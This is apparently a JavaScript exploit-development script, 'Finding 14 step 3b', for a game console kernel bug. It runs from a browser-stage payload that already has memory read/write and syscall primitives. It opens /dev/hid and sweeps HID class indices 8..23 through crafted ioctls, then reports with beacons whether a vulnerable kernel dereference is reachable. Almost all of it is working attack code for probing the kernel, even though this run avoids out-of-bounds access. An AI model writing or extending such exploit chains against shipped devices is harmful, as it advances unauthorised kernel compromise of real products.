// Finding 14 — step 3b: finish the class sweep (indices 8..23) for a LIVE type-0 class.
//
// Step 3 (classes 0..7): every handle resolved but sub-op 2 returned 0x0 = the class slot
// 0x83e30978[class] is empty, so 0x80cf0f30 bails at lVar9==0 BEFORE the vulnerable deref.
// The 13.60 live capture shows 0x83e30978/0x83e30918/0x83bddaf0 all-zero (no HID class
// registered), so the deref is likely device-gated. This run finishes the live sweep over
// the remaining class indices 8..23 to rule out a live class the console might have.
//
// Identical safe mechanism to step 3 (idx=0, NO OOB). A class that reaches the deref
// returns something other than 0x803b00xx AND differs from the empty-class 0x0 only if its
// ring has data; the real signal we want is any class whose handle makes 0x80cf0f30 proceed
// past lVar9. Non-destructive. Swap over payload.js, lint, reopen the User's Guide.
// Beacons: F14S / F14SUB.

const F14S_SYS_OPEN = 0x5;
const F14S_SYS_WRITE = 0x4;
const F14S_SYS_IOCTL = 0x36;
const F14S_HOPEN = 0x800c4802;
const F14S_SUBOP = 0xc0484851;
const F14S_BASE = 8; // first class index this run
const F14S_NCLASS = 16; // classes 8..23
const F14S_OUTSZ = 0x200;

function f14s_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let f14s = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const mkpath = (nm) => {
    const p = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(p + i, nm.charCodeAt(i));
    write8(p + nm.length, 0);
    return p;
  };

  const open_hid = f14s_syscall(F14S_SYS_OPEN, [mkpath('/dev/hid'), O_RDWR, 0]);
  open_hid.socket = true;
  const open_null = f14s_syscall(F14S_SYS_OPEN, [mkpath('/dev/null'), O_RDWR, 0]);

  const scr = malloc(8);
  write64(scr, 0);

  const sArg = [];
  const subcalls = [];
  const hopens = [];
  for (let k = 0; k < F14S_NCLASS; k++) {
    const cls = F14S_BASE + k;
    const sa = malloc(0x48);
    for (let i = 0; i < 0x48; i += 8) write64(sa + i, 0);
    write8(sa + 0x00, 2);
    write32(sa + 0x04, 0); // handle (patched)
    write32(sa + 0x08, 0); // count  (patched -> 1)
    write32(sa + 0x10, 0); // idx = 0 (in bounds; NO OOB)
    const out = malloc(F14S_OUTSZ);
    for (let i = 0; i < F14S_OUTSZ; i += 8) write64(out + i, 0);
    write64(sa + 0x40, out);
    sArg.push(sa);

    const ha = malloc(0x10);
    for (let i = 0; i < 0x10; i += 8) write64(ha + i, 0);
    write32(ha + 0x00, cls);
    write32(ha + 0x04, 0);
    write32(ha + 0x08, 0);
    const hopen = f14s_syscall(F14S_SYS_IOCTL, [0, F14S_HOPEN, ha]);
    hopen.fd = true;
    hopen.store_abs = [sa + 0x04];
    hopens.push(hopen);

    const sub = f14s_syscall(F14S_SYS_IOCTL, [0, F14S_SUBOP, sa]);
    sub.fd = true;
    subcalls.push(sub);
  }

  const wr = f14s_syscall(F14S_SYS_WRITE, [0, scr, 1]);
  open_null.forward = [{ to: wr, arg: 0 }];
  wr.store_abs = sArg.map((sa) => sa + 0x08);

  const calls = [open_hid, open_null, ...hopens, wr, ...subcalls];
  f14s = {
    open_hid_slot: 1,
    hopen_first_slot: 3,
    sub_first_slot: 3 + F14S_NCLASS + 1,
    sArg_off: sArg.map((sa) => sa - backing),
  };
  return calls;
}

function poc_main() {
  if (!f14s) {
    beacon('F14S', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u32 = (off) => stage_view.getUint32(off, true) >>> 0;
  const fd = slot(f14s.open_hid_slot);
  beacon('F14S', `hid_open=${fd} base=${F14S_BASE}`);
  flush_beacons();
  if (fd < 0) {
    beacon('F14S', 'VERDICT hid not open — stop');
    flush_beacons();
    return;
  }

  const reached = [];
  for (let k = 0; k < F14S_NCLASS; k++) {
    const cls = F14S_BASE + k;
    const hret = slot(f14s.hopen_first_slot + k);
    const sret = slot(f14s.sub_first_slot + k);
    const ph = u32(f14s.sArg_off[k] + 0x04);
    const pc = u32(f14s.sArg_off[k] + 0x08);
    const su = sret >>> 0;
    beacon(
      'F14SUB',
      `class=${cls} hopen=0x${(hret >>> 0).toString(16)} arg.handle=0x${ph.toString(16)} ` +
        `arg.count=${pc} subop2_ret=0x${su.toString(16)} (int=${sret})`,
    );
    if ((su & 0xffff0000) !== 0x803b0000) reached.push(`c${cls}:0x${su.toString(16)}`);
    if ((k & 3) === 3) flush_beacons();
  }
  flush_beacons();
  beacon(
    'F14S',
    `VERDICT classes ${F14S_BASE}..${F14S_BASE + F14S_NCLASS - 1} non-803b=[${reached.join(' ')}] ` +
      `(all 0x0 with empty 0x83e30978 => device-gated: deref needs a live HID class, none bindable)`,
  );
  flush_beacons();
}
